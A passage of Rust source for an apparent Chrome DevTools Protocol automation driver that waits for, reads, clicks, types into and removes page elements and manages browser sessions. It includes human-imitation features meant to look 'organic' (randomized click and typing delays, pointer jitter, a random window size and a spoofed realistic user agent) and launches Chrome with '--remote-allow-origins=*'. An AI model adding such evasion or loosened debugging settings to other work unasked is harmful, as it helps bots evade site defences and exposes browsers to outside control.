                            else if (secondary.includes(t)) score += t.length;
                        }}
                    }}
                    if (score === 0) continue;

                    if (['button', 'a', 'input', 'textarea', 'select'].includes(tag) || el.getAttribute('role') === 'button' || el.getAttribute('role') === 'menuitem') {{
                        score += 1;
                    }}

                    const built = __archonBuildSelector(el);
                    const entry = {{
                        score,
                        tag,
                        text: text.slice(0, 60),
                        aria_label: ariaLabel,
                        selector: built.selector,
                    }};
                    if (built.in_shadow) {{
                        entry.in_shadow = true;
                        entry.shadow_host = built.shadow_host;
                    }}
                    scored.push(entry);
                }}

                scored.sort((a, b) => b.score - a.score);
                return {{ items: scored.slice(0, {limit}) }};
            }})()"#
        );
        let val = self.evaluate_raw(&expr).await?;
        if let Some(err) = val.get("error").and_then(|v| v.as_str()) {
            bail!("{err}");
        }
        if let Some(items) = val.get("items").and_then(|v| v.as_array()) {
            return Ok(items.clone());
        }
        Ok(vec![])
    }

    async fn wait_for_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        match target {
            ElementTarget::Selector {
                selector,
                scope: None,
            } => self.wait_for_selector(selector, timeout).await,
            ElementTarget::Selector {
                selector,
                scope: Some(sc),
            } => {
                let sc_js = js_str(sc);
                let sel_js = js_str(selector);
                let expr = format!(
                    r#"(() => {{
                        {JS_DOM_HELPERS}
                        let root;
                        try {{
                            root = document.querySelector({sc_js});
                        }} catch (e) {{
                            return {{ kind: 'scope_invalid', detail: String(e) }};
                        }}
                        if (!root) return {{ kind: 'scope_missing' }};
                        try {{
                            const found = root.querySelector({sel_js}) || __archonQueryAllDeep(root, {sel_js})[0] || null;
                            return {{ kind: found !== null ? 'found' : 'missing' }};
                        }} catch (e) {{
                            return {{ kind: 'invalid', detail: String(e) }};
                        }}
                    }})()"#
                );
                let deadline = Instant::now() + timeout;
                loop {
                    let probe = self.evaluate_raw(&expr).await?;
                    match probe
                        .get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("missing")
                    {
                        "found" => return Ok(()),
                        "scope_invalid" => {
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(self.selector_error(sc, true, detail, None, None).await);
                        }
                        "invalid" => {
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(
                                self.selector_error(selector, true, detail, None, Some(sc)).await
                            );
                        }
                        "scope_missing" => {
                            if Instant::now() > deadline {
                                return Err(self
                                    .selector_error(sc, false, None, Some(timeout.as_secs()), None)
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                        _ => {
                            if Instant::now() > deadline {
                                return Err(self
                                    .selector_error(
                                        selector,
                                        false,
                                        None,
                                        Some(timeout.as_secs()),
                                        Some(sc),
                                    )
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            }
            ElementTarget::Label { label, scope } => {
                let scope_js = scope.map(js_str).unwrap_or_else(|| "null".to_string());
                let label_js = js_str(label);
                let expr = format!(
                    r#"(() => {{
                        {JS_DOM_HELPERS}
                        const scopeSel = {scope_js};
                        let root = document;
                        if (scopeSel !== null) {{
                            try {{
                                root = document.querySelector(scopeSel);
                            }} catch (e) {{
                                return {{ kind: 'scope_invalid', detail: String(e) }};
                            }}
                            if (!root) return {{ kind: 'scope_missing' }};
                        }}
                        return {{ kind: __archonFindByLabel(root, {label_js}) !== null ? 'found' : 'missing' }};
                    }})()"#
                );
                let deadline = Instant::now() + timeout;
                loop {
                    let probe = self.evaluate_raw(&expr).await?;
                    match probe
                        .get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("missing")
                    {
                        "found" => return Ok(()),
                        "scope_invalid" => {
                            let sc = scope.unwrap_or("");
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(self.selector_error(sc, true, detail, None, None).await);
                        }
                        "scope_missing" => {
                            if Instant::now() > deadline {
                                let sc = scope.unwrap_or("");
                                return Err(self
                                    .selector_error(sc, false, None, Some(timeout.as_secs()), None)
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                        _ => {
                            if Instant::now() > deadline {
                                let elements =
                                    self.list_interactive_elements(15, None, scope).await.ok();
                                let el_list = match elements {
                                    Some(ref list) => serde_json::to_string_pretty(list)
                                        .unwrap_or_else(|_| "(unable to enumerate elements)".into()),
                                    None => {
                                        "(unable to enumerate elements — the page may be restricted)"
                                            .into()
                                    }
                                };
                                let scope_note = scope
                                    .map(|sc| format!(" within scope '{sc}'"))
                                    .unwrap_or_default();
                                bail!(
                                    "No visible element with label \"{label}\"{scope_note} found within {}s.\n\nAvailable interactive elements (first 15):\n{el_list}",
                                    timeout.as_secs()
                                );
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            }
        }
    }

    async fn wait_for_selector(&self, sel: &str, timeout: Duration) -> Result<()> {
        // Tri-state probe: `found`, `missing` (valid selector, nothing yet — may
        // render late, so keep waiting), or `invalid` (the selector itself is not
        // parseable and can never match, so fail fast). Catching the throw in-page
        // lets us tell the two failure modes apart and attach a useful diagnostic
        // to both, instead of surfacing a raw CDP `SyntaxError`.
        let escaped = js_str(sel);
        let expr = format!(
            r#"(() => {{
                try {{
                    return {{kind: document.querySelector({escaped}) !== null ? 'found' : 'missing'}};
                }} catch (e) {{
                    return {{kind: 'invalid', detail: String(e)}};
                }}
            }})()"#
        );
        let deadline = Instant::now() + timeout;
        loop {
            let probe = self.evaluate_raw(&expr).await?;
            match probe
                .get("kind")
                .and_then(|v| v.as_str())
                .unwrap_or("missing")
            {
                "found" => return Ok(()),
                "invalid" => {
                    let detail = probe.get("detail").and_then(|v| v.as_str());
                    return Err(self.selector_error(sel, true, detail, None, None).await);
                }
                // 'missing' (or unexpected) — the element may render late; wait.
                _ => {
                    if Instant::now() > deadline {
                        return Err(self
                            .selector_error(sel, false, None, Some(timeout.as_secs()), None)
                            .await);
                    }
                    sleep(Duration::from_millis(200)).await;
                }
            }
        }
    }

    /// Build a diagnostic `Error` for a failed selector lookup, appending a
    /// bounded, best-effort menu of visible interactive elements so the caller
    /// can self-correct. Enumeration failure never masks the real problem: the
    /// menu degrades to a note while the original message is preserved.
    async fn selector_error(
        &self,
        sel: &str,
        invalid: bool,
        detail: Option<&str>,
        waited_secs: Option<u64>,
        scope: Option<&str>,
    ) -> anyhow::Error {
        let elements = match self.list_interactive_elements(15, None, scope).await {
            Ok(list) => Some(list),
            Err(e) => {
                warn!("failed to enumerate elements for selector diagnostics: {e}");
                None
            }
        };
        anyhow::anyhow!(format_selector_error(
            sel,
            invalid,
            detail,
            waited_secs,
            elements.as_deref()
        ))
    }

    async fn read_target_text(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<String> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();
        let expr = format!(
            "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; return el?.textContent ?? ''; }})()"
        );
        let val = self.evaluate_raw(&expr).await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_selector_text(&self, sel: &str, timeout: Duration) -> Result<String> {
        self.read_target_text(
            ElementTarget::Selector {
                selector: sel,
                scope: None,
            },
            timeout,
        )
        .await
    }

    async fn read_page_text(&self) -> Result<String> {
        let val = self.evaluate_raw("document.body?.innerText ?? ''").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_selection(&self) -> Result<String> {
        let val = self
            .evaluate_raw("window.getSelection()?.toString() ?? ''")
            .await?;
        Ok(val.as_str().unwrap_or("").trim().to_string())
    }

    async fn get_outer_html(&self) -> Result<String> {
        let val = self
            .evaluate_raw("document.documentElement.outerHTML")
            .await?;
        val.as_str()
            .map(str::to_owned)
            .ok_or_else(|| anyhow::anyhow!("document outerHTML was not a string"))
    }

    async fn target_center_coords(
        &self,
        target: ElementTarget<'_>,
        action_verb: &str,
    ) -> Result<(f64, f64)> {
        let resolve = target.resolve_js_expr();
        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const el = {resolve};
                if (!el) return null;
                el.scrollIntoView({{block:'center'}});
                const r = el.getBoundingClientRect();
                return {{x: r.x + r.width/2, y: r.y + r.height/2, w: r.width, h: r.height}};
            }})()"#
        );
        let desc = target.display();
        let coords = self.evaluate_raw(&expr).await?;
        let x = coords
            .get("x")
            .and_then(|v| v.as_f64())
            .ok_or_else(|| anyhow::anyhow!("Element {desc} is no longer available to {action_verb}"))?;
        let y = coords
            .get("y")
            .and_then(|v| v.as_f64())
            .ok_or_else(|| anyhow::anyhow!("Element {desc} is no longer available to {action_verb}"))?;
        let w = coords.get("w").and_then(|v| v.as_f64()).unwrap_or(0.0);
        let h = coords.get("h").and_then(|v| v.as_f64()).unwrap_or(0.0);

        let max_jitter = (f64::min(w, h) / 2.0 - 1.0).max(0.0);
        Ok((x + jitter_px(max_jitter), y + jitter_px(max_jitter)))
    }

    async fn hover_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        self.wait_for_target(target, timeout).await?;
        let (cx, cy) = self.target_center_coords(target, "hover").await?;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseMoved", "x": cx, "y": cy,
                "button": "none", "clickCount": 0
            }),
        )
        .await?;

        // Give hover-revealed menus/tooltips a moment to render.
        sleep(human_delay(120, 300)).await;
        Ok(())
    }

    async fn click_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        // Resolve the element first so an invalid selector or a missing one
        // surfaces the same self-correcting diagnostic as `type`/`read`.
        self.wait_for_target(target, timeout).await?;
        let (cx, cy) = self.target_center_coords(target, "click").await?;

        // Simulate cursor movement to the target before clicking.
        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseMoved", "x": cx, "y": cy,
                "button": "none", "clickCount": 0
            }),
        )
        .await?;

        // Brief pause between cursor arrival and press (human micro-hesitation).
        sleep(human_delay(30, 80)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mousePressed", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Randomized press duration (50-150 ms) instead of instant release.
        sleep(human_delay(50, 150)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseReleased", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Wait for any navigation triggered by the click to settle.
        // Give the browser a moment to start the transition, then poll
        // document.readyState until the new page is fully loaded.
        sleep(Duration::from_millis(150)).await;
        let deadline = Instant::now() + Duration::from_secs(15);
        loop {
            let state = self.evaluate_raw("document.readyState").await?;
            if state.as_str() == Some("complete") {
                return Ok(());
            }
            if Instant::now() > deadline {
                // Not necessarily an error — the click may not have
                // triggered a full navigation. Return Ok regardless.
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }
    }

    async fn type_target(
        &self,
        target: ElementTarget<'_>,
        text: &str,
        clear: bool,
        timeout: Duration,
    ) -> Result<()> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();

        // Focus the element.
        self.evaluate_raw(&format!(
            "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; el?.focus(); }})()"
        ))
        .await?;

        // Clear if requested.
        if clear {
            self.evaluate_raw(&format!(
                r#"(() => {{
                    {JS_DOM_HELPERS}
                    const el = {resolve};
                    if (el) {{ el.value = ''; el.dispatchEvent(new Event('input', {{bubbles:true}})); }}
                }})()"#
            ))
            .await?;
        }

        // Insert text via CDP Input domain with human-like pacing.
        // Short text (≤200 chars): per-character with 30-120 ms gaps.
        // Long text (>200 chars): word-chunked with 80-200 ms gaps to
        // keep total time reasonable while still looking organic.
        if text.len() <= 200 {
            for ch in text.chars() {
                self.send_cmd(
                    "Input.insertText",
                    serde_json::json!({"text": ch.to_string()}),
                )
                .await?;
                sleep(human_delay(30, 120)).await;
            }
        } else {
            // Word-chunked: split on spaces, insert each word + trailing space.
            let words = text.split_inclusive(' ');
            for word in words {
                self.send_cmd("Input.insertText", serde_json::json!({"text": word}))
                    .await?;
                sleep(human_delay(80, 200)).await;
            }
        }
        Ok(())
    }

    /// Paste text into an input, textarea, or contenteditable element by
    /// setting the value directly (bypassing per-keystroke insertion), so
    /// large payloads are inserted instantaneously.
    ///
    /// Returns `true` when the target was a contenteditable element: rich
    /// editors track their own internal state and may ignore or revert the
    /// programmatic change, so the caller should temper the confirmation.
    async fn paste_target(
        &self,
        target: ElementTarget<'_>,
        text: &str,
        clear: bool,
        timeout: Duration,
    ) -> Result<bool> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();
        let escaped_text = js_str(text);
        let clear_flag = if clear { "true" } else { "false" };

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const el = {resolve};
                if (!el) return false;
                el.focus();
                const text = {escaped_text};
                const clear = {clear_flag};

                if (el instanceof HTMLInputElement || el instanceof HTMLTextAreaElement) {{
                    const proto = el instanceof HTMLTextAreaElement
                        ? window.HTMLTextAreaElement.prototype
                        : window.HTMLInputElement.prototype;
                    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
                    const next = clear ? text : (el.value + text);
                    if (setter) {{
                        setter.call(el, next);
                    }} else {{
                        el.value = next;
                    }}
                    el.dispatchEvent(new Event('input', {{ bubbles: true }}));
                    el.dispatchEvent(new Event('change', {{ bubbles: true }}));
                    return 'input';
                }}

                if (el.isContentEditable) {{
                    if (clear) {{
                        el.textContent = text;
                    }} else {{
                        const span = document.createElement('span');
                        span.textContent = text;
                        el.appendChild(span);
                    }}
                    el.dispatchEvent(new InputEvent('input', {{
                        bubbles: true,
                        inputType: 'insertText',
                        data: text,
                    }}));
                    return 'contenteditable';
                }}

                return false;
            }})()"#
        );

        let desc = target.display();
        match self.evaluate_raw(&expr).await?.as_str() {
            Some("input") => Ok(false),
            Some("contenteditable") => Ok(true),
            _ => bail!("Element {desc} is not an input, textarea, or contenteditable element"),
        }
    }

    async fn remove_target(
        &self,
        target: ElementTarget<'_>,
        ancestors: u32,
        all: bool,
        timeout: Duration,
    ) -> Result<String> {
        self.wait_for_target(target, timeout).await?;

        let collect_expr = match target {
            ElementTarget::Selector { selector, scope } if all => {
                let sel_js = js_str(selector);
                let root_expr = match scope {
                    Some(sc) => format!("document.querySelector({})", js_str(sc)),
                    None => "document".to_string(),
                };
                format!(
                    "(() => {{ const r = {root_expr}; return r ? __archonQueryAllDeep(r, {sel_js}) : []; }})()"
                )
            }
            _ => {
                let resolve = target.resolve_js_expr();
                format!("(() => {{ const el = {resolve}; return el ? [el] : []; }})()")
            }
        };

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const matches = {collect_expr};
                if (!matches || matches.length === 0) {{
                    return {{ error: 'No matching elements found to remove.' }};
                }}
                const up = {ancestors};
                const targets = new Set();
                for (const m of matches) {{
                    let cur = m;
                    for (let i = 0; i < up; i++) {{
                        if (!cur.parentElement) {{
                            return {{ error: 'Cannot walk up ' + up + ' ancestor(s): reached root.' }};
                        }}
                        cur = cur.parentElement;
                    }}
                    if (cur === document.body || cur === document.documentElement) {{
                        return {{ error: 'Refusing to remove <' + cur.tagName.toLowerCase() + '> (ancestors=' + up + ' walked too far).' }};
                    }}
                    targets.add(cur);
                }}
                const removed = [];
                for (const el of targets) {{
                    const desc = '<' + el.tagName.toLowerCase() + (el.id ? '#' + el.id : '') + '>';
                    el.remove();
                    removed.push(desc);
                }}
                return {{ count: removed.length, removed: removed.slice(0, 10) }};
            }})()"#
        );

        let val = self.evaluate_raw(&expr).await?;
        if let Some(err) = val.get("error").and_then(|v| v.as_str()) {
            bail!("{err}");
        }
        let count = val.get("count").and_then(|v| v.as_u64()).unwrap_or(0);
        let removed: Vec<&str> = val
            .get("removed")
            .and_then(|v| v.as_array())
            .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
            .unwrap_or_default();
        if count == 1 && !removed.is_empty() {
            Ok(format!("Removed {}.", removed[0]))
        } else {
            let suffix = if count as usize > removed.len() {
                format!(" (showing first {})", removed.len())
            } else {
                String::new()
            };
            Ok(format!(
                "Removed {count} element(s){suffix}: {}",
                removed.join(", ")
            ))
        }
    }

    async fn press_key(
        &self,
        key: &str,
        target: Option<ElementTarget<'_>>,
        timeout: Duration,
    ) -> Result<()> {
        if let Some(t) = target {
            self.wait_for_target(t, timeout).await?;
            let resolve = t.resolve_js_expr();
            self.evaluate_raw(&format!(
                "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; el?.focus(); }})()"
            ))
            .await?;
        }

        let spec = key_event_spec(key);
        let down_type = if spec.text.is_some() {
            "keyDown"
        } else {
            "rawKeyDown"
        };
        let mut down_params = serde_json::json!({
            "type": down_type,
            "key": spec.key,
            "windowsVirtualKeyCode": spec.vk,
            "nativeVirtualKeyCode": spec.vk,
        });
        if !spec.code.is_empty() {
            down_params["code"] = serde_json::json!(spec.code);
        }
        if let Some(ref text) = spec.text {
            down_params["text"] = serde_json::json!(text);
        }
        self.send_cmd("Input.dispatchKeyEvent", down_params).await?;

        sleep(human_delay(40, 100)).await;

        let mut up_params = serde_json::json!({
            "type": "keyUp",
            "key": spec.key,
            "windowsVirtualKeyCode": spec.vk,
            "nativeVirtualKeyCode": spec.vk,
        });
        if !spec.code.is_empty() {
            up_params["code"] = serde_json::json!(spec.code);
        }
        self.send_cmd("Input.dispatchKeyEvent", up_params).await?;
        Ok(())
    }

    async fn evaluate(&self, script: &str) -> Result<serde_json::Value> {
        // `Runtime.evaluate` runs in the global scope where `return` is a
        // SyntaxError. If the script uses top-level `return`, wrap it in an IIFE.
        let expr = if has_return_statement(script) {
            format!("(() => {{ {script} }})()")
        } else {
            script.to_string()
        };
        self.evaluate_raw(&expr).await
    }

    async fn screenshot(&self, sel: Option<&str>, full_page: bool) -> Result<Vec<u8>> {
        let params = if let Some(s) = sel {
            let escaped = js_str(s);
            let box_expr = format!(
                r#"(() => {{
                    const el = document.querySelector({escaped});
                    if (!el) return null;
                    el.scrollIntoView();
                    const r = el.getBoundingClientRect();
                    return {{x:r.x, y:r.y, width:r.width, height:r.height}};
                }})()"#
            );
            let rect = self.evaluate_raw(&box_expr).await?;
            serde_json::json!({
                "format": "png",
                "clip": {
                    "x": rect.get("x").cloned().unwrap_or(serde_json::json!(0)),
                    "y": rect.get("y").cloned().unwrap_or(serde_json::json!(0)),
                    "width": rect.get("width").cloned().unwrap_or(serde_json::json!(1440)),
                    "height": rect.get("height").cloned().unwrap_or(serde_json::json!(900)),
                    "scale": 1
                }
            })
        } else if full_page {
            serde_json::json!({"format": "png", "captureBeyondViewport": true})
        } else {
            serde_json::json!({"format": "png"})
        };

        let result = self.send_cmd("Page.captureScreenshot", params).await?;
        let b64 = result
            .get("data")
            .and_then(|d| d.as_str())
            .context("CDP screenshot response had no 'data' field")?;
        use base64::Engine;
        base64::engine::general_purpose::STANDARD
            .decode(b64)
            .context("Failed to decode CDP screenshot base64")
    }

    async fn snapshot_ax_tree(&self) -> Result<String> {
        self.send_cmd("Accessibility.enable", serde_json::json!({}))
            .await?;

        let res = async {
            let frame_tree = self
                .send_cmd("Page.getFrameTree", serde_json::json!({}))
                .await?;
            let frame_id = frame_tree
                .pointer("/frameTree/frame/id")
                .and_then(|v| v.as_str());

            let params = match frame_id {
                Some(id) => serde_json::json!({ "frameId": id }),
                None => serde_json::json!({}),
            };
            self.send_cmd("Accessibility.getFullAXTree", params).await
        }
        .await;

        let _ = self
            .send_cmd("Accessibility.disable", serde_json::json!({}))
            .await;

        let tree = res?;
        let nodes = tree
            .get("nodes")
            .and_then(|v| v.as_array())
            .context("CDP Accessibility.getFullAXTree response had no 'nodes' array")?;

        Ok(format_ax_tree(nodes))
    }

    async fn current_url(&self) -> Result<String> {
        let val = self.evaluate_raw("location.href").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn title(&self) -> Result<String> {
        let val = self.evaluate_raw("document.title").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn is_alive(&self) -> bool {
        self.evaluate_raw("'alive'").await.is_ok()
    }

    async fn close(&self) -> Result<()> {
        if let Some(job_id) = self.take_managed_job() {
            // Archon owns this Chrome instance — stop it with the session.
            match ProcessRegistry::global().kill(&job_id).await {
                Ok(msg) => debug!("Stopped managed CDP Chrome: {msg}"),
                Err(e) => debug!("Failed to stop managed CDP Chrome job {job_id}: {e}"),
            }
        } else {
            // Attached to the user's own browser — never kill it. The
            // WebSocket connection closes when the CdpSession is dropped.
            debug!("CDP session closed (Chrome left running)");
        }
        Ok(())
    }
}

pub struct BrowserRegistry {
    session: Mutex<Option<Arc<CdpSession>>>,
}

impl BrowserRegistry {
    pub fn global() -> Arc<Self> {
        static INSTANCE: OnceLock<Arc<BrowserRegistry>> = OnceLock::new();
        INSTANCE
            .get_or_init(|| {
                Arc::new(Self {
                    session: Mutex::new(None),
                })
            })
            .clone()
    }

    /// `true` if a CDP endpoint is already serving on `port`.
    async fn cdp_reachable(port: u16) -> bool {
        reqwest::get(format!("http://127.0.0.1:{port}/json"))
            .await
            .is_ok_and(|r| r.status().is_success())
    }

    /// Wait for a freshly spawned Chrome to expose its CDP endpoint on `port`.
    /// Bails early if the Chrome job exited before it was ready.
    async fn wait_for_cdp_ready(port: u16, job_id: &str) -> Result<()> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_millis(500))
            .build()?;
        let url = format!("http://127.0.0.1:{port}/json");
        let deadline = Instant::now() + Duration::from_secs(CDP_START_TIMEOUT_SECS);
        let reg = ProcessRegistry::global();

        while Instant::now() < deadline {
            let job_finished = reg
                .list()
                .await
                .into_iter()
                .find(|j| j.id == job_id)
                .is_some_and(|j| j.finished);
            if job_finished {
                let out = reg.output(job_id, 20).await.unwrap_or_default();
                bail!(
                    "Managed Chrome exited before its CDP endpoint was ready (job {job_id}).\n{out}"
                );
            }
            if let Ok(resp) = client.get(&url).send().await
                && resp.status().is_success()
            {
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }

        let out = reg.output(job_id, 20).await.unwrap_or_default();
        bail!("Timed out waiting for managed Chrome to serve CDP at {url}\n{out}");
    }

    /// Connect to Chrome over CDP on `port`.
    ///
    /// Attaches if a Chrome with remote debugging is already listening;
    /// otherwise spawns a visible Chrome instance as a background job (via
    /// [`ProcessRegistry::start_with`]) and attaches once it is ready.
    async fn connect_cdp(port: u16, profile_dir: &str) -> Result<Arc<CdpSession>> {
        // Fast path: attach to an already-running Chrome.
        if Self::cdp_reachable(port).await {
            return Ok(Arc::new(CdpSession::connect(port).await?));
        }

        let chrome_bin = find_chrome_binary().with_context(|| {
            format!(
                "Nothing is listening on CDP port {port} and no Chrome/Chromium binary was found. \n\
                 Install one (e.g. google-chrome-stable), set CHROME_BIN, or start Chrome manually \n\
                 with --remote-debugging-port={port}"
            )
        })?;

        let profile = expand_tilde(profile_dir);
        std::fs::create_dir_all(&profile).with_context(|| {
            format!(
                "Failed to create CDP profile directory {}",
                profile.display()
            )
        })?;

        let args: Vec<String> = vec![
            format!("--remote-debugging-port={port}"),
            format!("--user-data-dir={}", profile.display()),
            "--remote-allow-origins=*".into(),
            "--no-first-run".into(),
            "--no-default-browser-check".into(),
            format!("--window-size={}", random_window_size()),
            format!("--user-agent={REALISTIC_UA}"),
            "about:blank".into(),
        ];

        let reg = ProcessRegistry::global();
        let job = reg
            .start_with(&SpawnOptions {
                command: chrome_bin.to_string_lossy().into_owned(),
                args: args.clone(),
                cwd: None,
                env: vec![],
                source: "browser".into(),
            })
            .await?;
        info!(
            "Spawning managed Chrome for CDP (job {}): {} {}",
            job.id,
            chrome_bin.display(),
            args.join(" ")
        );

        let connected = async {
            Self::wait_for_cdp_ready(port, &job.id).await?;
            CdpSession::connect(port).await
        }
        .await;

        match connected {
            Ok(session) => {
                session.set_managed_job(Some(job.id));
                Ok(Arc::new(session))
            }
            Err(e) => {
                // Don't leave a half-started Chrome running.
                let _ = reg.kill(&job.id).await;
                Err(e)
            }
        }
    }

    async fn get_or_init(
        &self,
        port: u16,
        cdp_profile_dir: &str,
        tab_selector: Option<&str>,
    ) -> Result<Arc<CdpSession>> {
        let tab_sel = tab_selector.map(str::trim).filter(|s| !s.is_empty());
        let mut guard = self.session.lock().await;

        if let Some(ref existing) = *guard {
            let alive = existing.is_alive().await;
            if alive {
                match list_page_targets(port).await {
                    Ok(pages) if !pages.is_empty() => {
                        let desired = resolve_page_target(&pages, tab_sel)?;
                        if desired.id == existing.target_id {
                            return Ok(Arc::clone(existing));
                        }
                        info!(
                            "Switching CDP session from tab '{}' to '{}'",
                            existing.target_id, desired.id
                        );
                        let next = CdpSession::connect_target(desired).await?;
                        next.set_managed_job(existing.take_managed_job());
                        let next = Arc::new(next);
                        *guard = Some(Arc::clone(&next));
                        return Ok(next);
                    }
                    Ok(_) if tab_sel.is_some() => {
                        bail!("No 'page' target found in CDP target list. Is a tab open?");
                    }
                    Err(e) if tab_sel.is_some() => {
                        return Err(e);
                    }
                    Ok(_) | Err(_) => {
                        return Ok(Arc::clone(existing));
                    }
                }
            }
            warn!("Existing browser session is stale; reconnecting...");
            if let Some(stale) = guard.take() {
                let _ = stale.close().await;
            }
        }

        let session = Self::connect_cdp(port, cdp_profile_dir).await?;
        // Store immediately so a managed Chrome process is never leaked if tab switching fails.
        *guard = Some(Arc::clone(&session));

        if let Some(sel) = tab_sel {
            let pages = list_page_targets(port).await?;
            let desired = resolve_page_target(&pages, Some(sel))?;
            if desired.id != session.target_id {
                let next = CdpSession::connect_target(desired).await?;
                next.set_managed_job(session.take_managed_job());
                let next = Arc::new(next);
                *guard = Some(Arc::clone(&next));
                return Ok(next);
            }
        }

        Ok(session)
    }

    pub async fn status(&self) -> String {
        let guard = self.session.lock().await;
        let Some(ref session) = *guard else {
            return "Browser status: inactive (no open session).".into();
        };
        let url = session.current_url().await.unwrap_or_default();
        let title = session.title().await.unwrap_or_default();
        let label = session.label();
        format!("Browser status: active ({label})\nURL: {url}\nTitle: {title}")
    }

    pub async fn close(&self) -> Result<String> {
        let existing = self.session.lock().await.take();
        match existing {
            Some(session) => {
                let _ = session.close().await;
                Ok("Browser session closed.".into())
            }
            None => Ok("No active browser session.".into()),
        }
    }

    /// Called by `CoreEngine::run` on shutdown.
    pub async fn shutdown(&self) {
        if let Some(session) = self.session.lock().await.take() {
            info!("Shutting down active browser session...");
            let _ = session.close().await;
        }
    }
}

/// Returns `true` if the script contains a *top-level* `return` statement.
///
/// A `return` only counts as top-level when it is **not** nested inside a
/// function body (a `function (...) { ... }`, `function { ... }`, or
/// `=> { ... }` body). This correctly ignores `return`s that belong to an
/// inner callback (for example
/// `[1,2,3].map(function (x) { return x * 2; })`), which would otherwise
/// suppress the required top-level `return` and make the whole expression
/// evaluate to `undefined` (serialised as `null`).
///
/// A `return` inside a *plain* block is still top-level, e.g.
/// `if (x) { return 1; }` or `{ return 'a'; }`.
///
/// String literals, template literals, and line/block comments are skipped,
/// so the substring "return" (e.g. inside a CSS selector such as
/// `.return-btn`) never triggers a false positive.
fn has_return_statement(script: &str) -> bool {
    let chars: Vec<char> = script.chars().collect();
    let n = chars.len();
    let is_ident = |ch: char| ch.is_ascii_alphanumeric() || ch == '_';

    let mut i = 0;
    let mut paren_depth: i32 = 0;
    let mut brace_stack: Vec<bool> = Vec::new(); // true = function body
    let mut fn_awaiting_paren = false; // saw `function`; a param-list `(` may follow
    let mut fn_param_depth: Option<i32> = None; // open depth of a function param list
    let mut next_brace_is_fn = false; // the next `{` opens a function body

    while i < n {
        let c = chars[i];

        // Line comment: skip to the end of the line.
        if c == '/' && i + 1 < n && chars[i + 1] == '/' {
            while i < n && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }
        // Block comment: skip to the closing `*/`.
        if c == '/' && i + 1 < n && chars[i + 1] == '*' {
            i += 2;
            while i + 1 < n && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i += 2; // consume the closing `*/` (or run off the end)
            continue;
        }
        // String / template literal: skip to the matching (unescaped) quote.
        if c == '"' || c == '\'' || c == '`' {
            let quote = c;
            i += 1;
            while i < n && chars[i] != quote {
                if chars[i] == '\\' {
                    i += 1; // skip the escaped character
                }
                i += 1;
            }
            i += 1; // skip the closing quote (or run off the end)
            continue;
        }
        if c.is_whitespace() {
            i += 1;
            continue;
        }

        // `function` keyword (whole word).
        if c == 'f'
            && chars[i..]
                .iter()
                .collect::<String>()
                .starts_with("function")
            && chars.get(i + 8).map(|ch| !is_ident(*ch)).unwrap_or(true)
        {
            fn_awaiting_paren = true;
            next_brace_is_fn = true; // covers a paramless `function { ... }`
            i += 8;
            continue;
        }

        // Arrow `=>` (a `=` immediately followed by `>`).
        if c == '=' && i + 1 < n && chars[i + 1] == '>' {
            next_brace_is_fn = true;
            i += 2;
            continue;
        }

        match c {
            '(' => {
                paren_depth += 1;
                if fn_awaiting_paren {
                    fn_param_depth = Some(paren_depth);
                    fn_awaiting_paren = false;
                }
                i += 1;
            }
            ')' => {
                paren_depth -= 1;
                if matches!(fn_param_depth, Some(d) if paren_depth == d - 1) {
                    next_brace_is_fn = true;
                    fn_param_depth = None;
                }
                i += 1;
            }
            '{' => {
                brace_stack.push(next_brace_is_fn);
                next_brace_is_fn = false;
                fn_awaiting_paren = false;
                i += 1;
            }
            '}' => {
                brace_stack.pop();
                i += 1;
            }
            'r' if paren_depth == 0 => {
                let is_word = chars.get(i + 6).map(|ch| !is_ident(*ch)).unwrap_or(true);
                if chars[i..].iter().collect::<String>().starts_with("return") && is_word {
                    // A top-level `return` unless we are nested inside a
                    // function body (a callback), in which case it is not the
                    // top-level return the driver needs.
                    if !brace_stack.iter().any(|&b| b) {
                        return true;
                    }
                }
                i += 1;
            }
            _ => {
